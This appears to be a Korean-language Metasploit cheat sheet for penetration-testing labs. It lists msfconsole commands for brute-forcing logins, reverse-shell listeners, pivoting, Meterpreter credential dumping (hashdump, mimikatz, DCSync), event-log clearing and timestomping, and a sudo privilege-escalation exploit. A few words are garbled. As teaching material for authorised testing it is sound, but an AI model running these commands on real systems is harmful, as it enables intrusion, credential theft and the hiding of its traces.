# Metasploit

# Metasploit — msfconsole 활용

---

## 1. DB / Workspace 관리

스캔 결과, 크리덴셔, 세션 이력을 자동으로 저장해두면 큰 규모 평가에서 특히 유용하다. 초기 설정 한 번만 해두면 이후 세션마다 재사용됨.

```bash
# 최초 1회 설정
sudo msfdb init
sudo systemctl start postgresql   # 이미 떠 있으면 생략

msfconsole
db_status                          # 연결 확인

# workspace로 평가 대상별 분리
workspace                          # 목록 확인 (* = 현재)
workspace -a <이름>                 # 새로 만들고 전환
workspace <이름>                    # 전환
workspace -d <이름>                 # 삭제

# nmap 결과를 DB에 자동 저장
db_nmap -sV -p- <IP>               # 일반 nmap과 옵션 동일
db_import scan.xml                 # 외부에서 이미 뚀 -oX 결과 가져오기

# 저장된 정보 조회
hosts                              # 발견한 호스트
services                           # 서비스/포트
vulns                              # 취약점
creds                              # 자동 수집된 크리덴셔 (auxiliary 로그인 스캐너 성공 시 자동 저장)
loot                               # 덤프한 파일/해시 등

# 리포트용 내보내기
db_export -f xml /root/scan.xml
```

---

## 2. 모듈 검색/사용 기본

```bash
search <키워드>                     # 예: search tomcat, search type:exploit smb
search cve:2021 platform:linux

use <모듈경로>                      # 예: use exploit/multi/handler
info                                # 현재 모듈 상세 설명
show options                        # 필요한 옵션 확인
show payloads                       # 이 exploit이 지원하는 페이로드 목록
show targets                        # 현재 모듈의 대상 OS·아키텍처별 실행 방식 확인
check                               # 모듈이 제공하는 취약성 사전 검사 (결과가 exploit 성공을 보장하지는 않음)

set <옵션> <값>
# set Rhosts <IP>
# set Lhost tun0
# set RPORT <PORT>
setg <옵션> <값>                    # 전역 설정 (모듈 바꿔도 유지, LHOST 등에 유용)
unset <옵션>
unsetg <옵션>

run / exploit                       # 실행
exploit -j                          # 백그라운드로 실행 (핸들러 등)
back                                 # 현재 모듈에서 빠져나가기
```
`RHOSTS`는 대상 주소이고 `RPORT`는 대상 서비스 포트다.   
리버스 페이로드의 `LHOST`와 `LPORT`는 대상이 다시 연결할 공격 머신의 주소와 포트다.   
`search` 결과의 번호는 바뀔 수 있으므로 `use`에는 모듈의 전체 경로를 사용한다.  

---

## 3. Auxiliary 스캐너 활용

포트스캔뿐만 아니라 로그인 브루트포스, 정보 수집용 모듈도 이 카테고리.

```bash
# 로그인 브루트포스 (성공 시 creds에 자동 저장됨)
use auxiliary/scanner/http/tomcat_mgr_login
set rhosts <IP>
set stop_on_success true
run

use auxiliary/scanner/ssh/ssh_login
set rhosts <IP>
set user_file users.txt
set pass_file passwords.txt
run

# SMB MS17-010 취약점 검사 - 2017년에 나온 보안 공지
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <IP>
run
# Host is likely VULNERABLE to MS17-010 이 뜰 경우 exploit/windows/smb/ms17_010_psexec 사용 가능


# 정보 수집형
use auxiliary/scanner/smb/smb_version
use auxiliary/scanner/portscan/tcp
set rhosts <대역>
set ports 1-1000
run
```
### SMB 관리자 자격증명이 있을 때 — psexec

```bash
use exploit/windows/smb/psexec
set RHOSTS <IP>
set SMBUser <사용자>
set SMBPass <비밀번호>
set LHOST <칼리IP>
show options
run
```

이 모듈은 유효한 관리자 자격증명이나 해시로 원격 실행한다.  
`exploit/windows/smb/ms17_010_psexec`와는 다른 모듈이다.  
---

## 4. exploit/multi/handler — 리버스쉘 리스너

msfvenom으로 만든 페이로드를 실행시켰을 때 받는 쪽.

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_tcp   # msfvenom과 동일한 페이로드로 맞출 것
set LHOST <칼리IP>
set LPORT 4444
set ExitOnSession false            # 세션 하나 받아도 리스너 계속 대기 (다수 타겟 노릴 때)
exploit -j                         # -j로 백그라운드 실행해야 다른 명령어 이어서 칠 수 있음
```

---

## 5. 세션 관리

```bash
sessions -l                        # 활성 세션 목록
sessions -i <ID>                   # 특정 세션으로 진입
sessions -k <ID>                   # 세션 종료
background                         # (세션 안에서) 현재 세션 백그라운드로 보내기, Ctrl+Z 도 동일

sessions -u <ID>                   # 일반 shell → meterpreter 업그레이드 시도
jobs -l                             # 백그라운드에서 실행 중인 작업 확인
jobs -k <작업ID>                    # 지정한 작업 종료
```
세션은 대상과 맺은 연결이고, 작업은 Metasploit이 백그라운드에서 실행하는 모듈이다.   
`background`는 세션 연결을 유지한 채 `msfconsole`로 돌아간다. 로컬 exploit의 `SESSION` 옵션에는 `sessions -l`에서 확인한 기존 연결 번호를 넣는다.  

---

## 6. 피뱽팅 — autoroute + socks_proxy

이미 잡은 세션(Meterpreter)을 통해 msfconsole 안의 다른 모듈들이 내부망에 도달하게 만드는 방법. **msfconsole 내부 모듈에만 적용되고, 칼리의 일반 nmap 같은 외부 도구는 여전히 못 쓸** — 외부 도구까지 쓰려면 socks_proxy 모듈로 SOCKS 프록시를 추가로 열어야 한다.

```bash
# 방법 1 — post 모듈로 라우트 추가
use post/multi/manage/autoroute
set session <세션ID>
set subnet <내부대역>              # ← 수정, 예: 172.16.8.0
set netmask 255.255.255.0
run

# 방법 2 — meterpreter 안에서 직접
sessions -i <세션ID>
meterpreter > run autoroute -s <내부대역>/24

# 라우트 확인
route print

# msfconsole 밖 도구(nmap, curl 등)까지 쓰려면 SOCKS 프록시 추가로 열기
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
run -j

# proxychains.conf 마지막 줄에 추가
socks5 127.0.0.1 1080
proxychains nmap ...               # 09_피버팅_터널링에서 다루었던 nmap+proxychains 구조적 한계가 여기도 동일하게 적용됨
```

---

## 7. Meterpreter 핵심 명령어 (post-exploitation)

```bash
getuid                             # 현재 권한 확인
sysinfo                            # OS/아키텍처 확인
shell                              # Meterpreter에서 대상 OS의 기본 셸 실행
getsystem                          # 알려진 로컬 privesc 기법 자동 시도 (Windows)

# 프로세스 이동 (안정성/권한 확보 목적)
ps                                  # 프로세스 목록
migrate <PID>                       # 예: lsass.exe로 이동 후 해시 덤프, 64비트 프로세스로 이동해야 kiwi 64비트 정상 작동

# 파일시스템
ls / cd / pwd / cat / download <원격경로> / upload <로컬경로> <원격경로>

# 크리덴셔 덤핑
hashdump                            # SAM 해시 (또는 run post/windows/gather/hashdump)
load kiwi                           # mimikatz 포팅 버전 (반드시 migrate로 64비트 프로세스 이동 후 로드)
creds_all                           # kiwi — 메모리상 평문 크리덴셔 전부
lsa_dump_sam                        # kiwi — LSA SAM
dcsync_ntlm krbtgt                  # kiwi — DCSync로 특정 계정 해시 획득 (DA 권한 필요)

# 흔적 정리
clearev                             # 이벤트 로그 삭제 (Windows)
timestomp <파일>                    # 파일 타임스탬프 조작
```
`meterpreter >`에서는 Meterpreter 명령을 사용한다.  
`shell` 실행 후 `C:\...>`가 보이면 CMD, `PS C:\...>`가 보이면 PowerShell 명령을 사용한다.  
### 대상 OS 셸 열기

Meterpreter의 `getuid`는 현재 사용자 확인 명령이다. `whoami`, `id`, `sudo -V`는 대상 OS 셸에서 실행한다.

```text
# Meterpreter에서 대상 OS 셸 열기
meterpreter > shell

# 대상이 Linux일 때
$ whoami
$ id
$ sudo -V
$ cat /etc/os-release

# 대상 OS 셸을 닫고 Meterpreter로 복귀
$ exit
```

### 기존 세션을 이용한 Sudo 권한 상승

대상에서 확인한 Sudo 버전과 배포판을 취약점 자료 및 모듈의 `info`와 대조한다. 버전 문자열만으로 취약 여부를 확정하지 않는다. `sudo_baron_samedit`은 CVE-2021-3156에 해당하는 로컬 exploit 모듈이다.

Meterpreter로 돌아온 뒤 `background`로 `msfconsole`에 복귀하여 실행한다.

```text
# Baron Samedit (CVE-2021-3156): Sudo 1.8.2~1.8.31p2 및 1.9.0~1.9.5p1이 영향 범위
# 배포판이 보안 패치를 적용했을 수 있으므로 버전 번호만으로 취약 여부를 확정하지 않는다.

# Sudo 관련 모듈 검색 및 적용 조건 확인
search sudo
use exploit/linux/local/sudo_baron_samedit
info
show targets
show options

# 이미 연결된 대상 세션과 새 연결을 받을 주소 지정
set SESSION <세션ID>
set LHOST <내IP>

# 취약 가능성 검사 후 권한 상승 시도
check
run
```

성공해 새 세션이 열리면 5번의 `sessions -l`로 번호를 확인하고, 그 세션에서 `getuid`로 root 권한인지 확인한다.

---

## 8. Resource Script — 반복 작업 자동화

매번 같은 set 시퀀스를 치는 대신 스크립트로 저장해서 한 번에 실행.

```bash
# handler.rc 예시
cat > handler.rc << 'EOF'
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_tcp
set LHOST <칼리IP>
set LPORT 4444
set ExitOnSession false
exploit -j
EOF

msfconsole -r handler.rc            # 콘솔 시작하면서 바로 실행
# 또는 콘솔 안에서
resource handler.rc

# 커맨드라인에서 원라이너로 (스크립트 파일 없이)
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter_reverse_tcp; set LHOST <칼리IP>; set LPORT 4444; exploit -j"
```
---

## 9. 외부 Metasploit 모듈 등록

SearchSploit이나 다른 곳에서 구한 **Metasploit용 모듈 파일**은 `msfconsole`의 `search`에 자동으로 추가되지 않는다. 모듈 종류에 맞는 디렉터리에 복사해야 한다.

```bash
# 현재 사용자 확인 — 모듈은 msfconsole을 실행할 사용자의 홈에 둔다
whoami
echo "$HOME"

# exploit 모듈을 사용자 모듈 경로에 복사
mkdir -p "$HOME/.msf4/modules/exploits/custom"
cp ./<모듈파일>.rb "$HOME/.msf4/modules/exploits/custom/"

# 파일 확인
ls -l "$HOME/.msf4/modules/exploits/custom/"
```

```text
# 파일을 복사한 뒤 msfconsole을 새로 시작했다면 바로 검색
msfconsole -q
search <모듈명>

# msfconsole이 이미 실행 중일 때 파일을 추가했다면
reload_all
search <모듈명>

# 검색 결과에 표시된 전체 경로로 선택
use exploit/custom/<모듈명>
info
show options
```

`reload_all`은 모듈 목록을 다시 읽는다. 새로 시작한 `msfconsole`은 시작할 때 사용자 모듈을 읽으므로 보통 필요 없다. 모듈을 한 번 복사하면 같은 환경에서는 다시 복사할 필요가 없지만, 실습 머신이 초기화되면 파일도 사라질 수 있다.

### 검색되지 않을 때

```bash
# 모듈을 복사한 사용자와 msfconsole을 실행한 사용자가 같은지 확인
whoami
echo "$HOME"
ls -l "$HOME/.msf4/modules/exploits/custom/"
```

- 모듈을 복사한 사용자와 `msfconsole`을 실행한 사용자가 다르면 서로 다른 `.msf4` 경로를 본다.
- 경로는 `modules/exploits/...`처럼 **모듈 종류별 디렉터리**를 포함해야 한다. `modules/` 바로 아래에 파일을 두지 않는다.
- `reload_all` 후에도 없으면 `msfconsole`의 모듈 로드 오류를 확인한다. `.rb` 파일이라고 해서 모두 Metasploit 모듈인 것은 아니다.

---

## 10. 대상 주소와 페이로드 연결 방향

`show options`는 **Module options**와 **Payload options**를 나눠 보여준다. 같은 화면의 포트라도 어느 연결에 쓰이는지 먼저 구분한다.

| 옵션 | 의미 |
| --- | --- |
| `RHOSTS` | exploit 모듈이 요청을 보낼 대상 주소 또는 목록 |
| `RPORT` | exploit 모듈이 접속할 서비스 포트 |
| `RHOST` | bind 페이로드에 연결할 대상 주소. 단일 대상이면 보통 `RHOSTS`와 같음 |
| `VHOST` | HTTP 요청의 `Host` 헤더에 넣을 사이트 이름 |
| `TARGETURI` | 웹앱의 경로. 전체 URL이 아니라 `/` 또는 `/app/` 같은 경로 |
| `LHOST` | reverse 페이로드가 되돌아올 주소 |
| `LPORT` | 페이로드가 사용하는 포트. 어느 머신에서 열리는지는 연결 방향에 따라 다름 |

```text
reverse_tcp: 대상 → LHOST:LPORT
             내 쪽에서 기다리고 대상이 연결한다.

bind_tcp:    내 쪽 → RHOST:LPORT
             대상에서 기다리고 내가 연결한다.
```

따라서 **reverse 페이로드의 `LPORT`는 내 리스너 포트**, **bind 페이로드의 `LPORT`는 대상이 열 셸 포트**다. `RPORT`는 exploit이 접근하는 서비스 포트이므로 셸 포트와 별개다.

### 실행 결과 해석

```text
로그인 성공 → 업로드 성공 → 페이로드 실행 성공 → 세션 열림
```

앞 단계가 성공해도 **세션이 열렸다는 메시지가 없으면 셸 연결은 실패한 것**이다. bind 페이로드라면 Metasploit을 실행한 머신에서 대상의 `LPORT`까지 연결할 수 있는지 확인한다. reverse 페이로드라면 대상이 `LHOST:LPORT`에 도달할 수 있는지 확인한다.

포트 포워딩을 사용하는 경우에는 서비스 요청과 셸 연결이 서로 다른 포트를 쓸 수 있다. 각 연결 경로는 [Pivoting And Tunneling](../pivoting-and-tunneling.md)의 SSH `-L` 부분에서 확인한다.
